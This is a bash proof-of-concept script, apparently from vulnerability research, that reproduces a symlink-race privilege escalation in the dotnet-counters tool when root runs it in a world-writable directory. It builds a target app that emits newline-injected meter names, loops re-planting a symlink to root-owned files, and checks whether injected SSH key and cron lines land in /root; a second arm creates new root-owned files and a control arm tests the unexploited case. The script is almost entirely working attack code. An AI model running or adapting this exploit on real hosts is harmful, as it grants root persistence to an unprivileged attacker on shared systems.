#!/bin/bash
# V4-H044 inert lab: cross-identity (runner user vs root) dotnet-counters output append.
set -uo pipefail
ROOT=$PWD
WORK=/tmp/v4h044-custody
rm -rf "$WORK"; mkdir -p "$WORK"

echo "V4H044 install SDK 11.0.101"
curl -sSL https://dot.net/v1/dotnet-install.sh -o /tmp/v4h044-di.sh
bash /tmp/v4h044-di.sh --version 11.0.101 --install-dir "$WORK/dotnet" >/dev/null 2>&1
export DOTNET_ROOT="$WORK/dotnet"
export PATH="$DOTNET_ROOT:$PATH"
"$DOTNET_ROOT/dotnet" --info | grep -E 'Version:|RID:' | head -3

echo "V4H044 install dotnet-counters 10.0.750501"
"$DOTNET_ROOT/dotnet" tool install --tool-path "$WORK/tools" dotnet-counters --version 10.0.750501 >/tmp/v4h044-install.log 2>&1
echo "V4H044 installed: $(ls "$WORK/tools")"

echo "V4H044 build synthetic target (net11.0)"
"$DOTNET_ROOT/dotnet" build "$ROOT/v4-h044-counters-custody/CounterTarget" -c Release -o "$WORK/target" >/tmp/v4h044-build.log 2>&1
echo "V4H044 build rc=$? binary=$(ls "$WORK/target/CounterTarget.dll" 2>/dev/null)"

# Attacker-owned, world-writable output directory.
SHARED=/tmp/v4h044-shared
rm -rf "$SHARED"; mkdir -p "$SHARED"; chmod 777 "$SHARED"
# Attacker's shared writeability check (the runner user can create files here).
echo "V4H044 shared_dir_mode=$(stat -c %a "$SHARED") shared_owner=$(stat -c %U "$SHARED")"

# Root-owned sentinel (victim file), mode 600.
sudo install -o root -g root -m 600 /dev/null /root/v4h044-sentinel
printf 'V4H044-ROOT-SENTINEL-ORIGINAL\n' | sudo tee /root/v4h044-sentinel >/dev/null
sudo chown root:root /root/v4h044-sentinel
sudo chmod 600 /root/v4h044-sentinel
echo "V4H044 sentinel_before=$(sudo stat -c '%s %i %U:%G %a' /root/v4h044-sentinel) sha=$(sudo sha256sum /root/v4h044-sentinel | awk '{print $1}')"
echo "V4H044 attacker_direct_read_before: $(cat /root/v4h044-sentinel 2>&1 || true)"

# The attacker's process: runner-owned, emits the newline-injected "System.Runtime" meter.
"$DOTNET_ROOT/dotnet" "$WORK/target/CounterTarget.dll" >/tmp/v4h044-target.log 2>&1 &
APP=$!
sleep 2
echo "V4H044 attacker_app_pid=$APP owner=$(ps -o user= -p $APP | tr -d ' ')"

# Attacker loop: after the root tool's Initialize delete, re-plant the symlink.
( while true; do ln -sfn /root/v4h044-sentinel "$SHARED/counter.csv"; sleep 0.05; done ) &
LOOP=$!

# Root victim: documented default output (counter.csv in CWD), in the shared dir.
( cd "$SHARED" && sudo env DOTNET_ROOT="$DOTNET_ROOT" HOME=/root "$WORK/tools/dotnet-counters" collect -p "$APP" --duration 00:00:04 ) >/tmp/v4h044-root.log 2>&1
RC=$?
kill "$LOOP" 2>/dev/null; kill "$APP" 2>/dev/null; wait "$APP" 2>/dev/null
echo "V4H044 root_collect_rc=$RC"
echo "V4H044 shared_counter_is_symlink=$(test -L "$SHARED/counter.csv" && echo yes || echo no)"
echo "V4H044 root_log:"; cat /tmp/v4h044-root.log

echo "V4H044 sentinel_after=$(sudo stat -c '%s %i %U:%G %a' /root/v4h044-sentinel)"
echo "V4H044 sentinel_sha_after=$(sudo sha256sum /root/v4h044-sentinel | awk '{print $1}')"
echo "V4H044 injected_line_count=$(sudo grep -a -c 'V4H044-INJECTED' /root/v4h044-sentinel 2>/dev/null || true)"
echo "V4H044 ssh_line_count=$(sudo grep -a -c '^ssh-ed25519 ' /root/v4h044-sentinel 2>/dev/null || true)"
echo "V4H044 cron_line_count=$(sudo grep -a -c '^\* \* \* \* \* root /usr/bin/id' /root/v4h044-sentinel 2>/dev/null || true)"
echo "V4H044 attacker_direct_read_after: $(cat /root/v4h044-sentinel 2>&1 || true)"
echo "V4H044 sentinel_head:"; sudo head -3 /root/v4h044-sentinel | cat -v

# Arm B: dangling symlink creates a NEW root-owned file under /root.
SHARED2=/tmp/v4h044-shared2
rm -rf "$SHARED2"; mkdir -p "$SHARED2"; chmod 777 "$SHARED2"
sudo rm -f /root/v4h044-created
echo "V4H044 created_before=$(sudo test -e /root/v4h044-created && echo yes || echo no)"
"$DOTNET_ROOT/dotnet" "$WORK/target/CounterTarget.dll" >/tmp/v4h044-target2.log 2>&1 &
APP2=$!
sleep 2
( while true; do ln -sfn /root/v4h044-created "$SHARED2/counter.csv"; sleep 0.05; done ) &
LOOP2=$!
( cd "$SHARED2" && sudo env DOTNET_ROOT="$DOTNET_ROOT" HOME=/root "$WORK/tools/dotnet-counters" collect -p "$APP2" --duration 00:00:04 ) >/tmp/v4h044-root2.log 2>&1
RC2=$?
kill "$LOOP2" 2>/dev/null; kill "$APP2" 2>/dev/null; wait "$APP2" 2>/dev/null
echo "V4H044 armB_root_collect_rc=$RC2"
echo "V4H044 created_after=$(sudo stat -c '%s %i %U:%G %a' /root/v4h044-created 2>/dev/null || echo missing)"
echo "V4H044 created_injected_line_count=$(sudo grep -a -c 'V4H044-INJECTED' /root/v4h044-created 2>/dev/null || true)"
echo "V4H044 created_cron_line_count=$(sudo grep -a -c '^\* \* \* \* \* root /usr/bin/id' /root/v4h044-created 2>/dev/null || true)"
echo "V4H044 created_head:"; sudo head -2 /root/v4h044-created 2>/dev/null | cat -v

# Control: pre-planted symlink, NO re-plant loop -> Initialize deletes the link.
SHARED3=/tmp/v4h044-shared3
rm -rf "$SHARED3"; mkdir -p "$SHARED3"; chmod 777 "$SHARED3"
sudo rm -f /root/v4h044-ctl
printf 'V4H044-ROOT-CONTROL-ORIGINAL\n' | sudo tee /root/v4h044-ctl >/dev/null
sudo chown root:root /root/v4h044-ctl; sudo chmod 600 /root/v4h044-ctl
ln -s /root/v4h044-ctl "$SHARED3/counter.csv"
"$DOTNET_ROOT/dotnet" "$WORK/target/CounterTarget.dll" >/tmp/v4h044-target3.log 2>&1 &
APP3=$!
sleep 2
( cd "$SHARED3" && sudo env DOTNET_ROOT="$DOTNET_ROOT" HOME=/root "$WORK/tools/dotnet-counters" collect -p "$APP3" --duration 00:00:04 ) >/tmp/v4h044-root3.log 2>&1
RC3=$?
kill "$APP3" 2>/dev/null; wait "$APP3" 2>/dev/null
echo "V4H044 ctl_root_collect_rc=$RC3"
echo "V4H044 ctl_shared_counter_is_symlink=$(test -L "$SHARED3/counter.csv" && echo yes || echo no)"
echo "V4H044 ctl_shared_counter_is_regular=$(test -f "$SHARED3/counter.csv" && test ! -L "$SHARED3/counter.csv" && echo yes || echo no) size=$(stat -c %s "$SHARED3/counter.csv" 2>/dev/null)"
echo "V4H044 ctl_target_size=$(sudo stat -c %s /root/v4h044-ctl) ctl_target_injected=$(sudo grep -a -c 'V4H044-INJECTED' /root/v4h044-ctl 2>/dev/null || true)"
echo "V4H044 DONE"
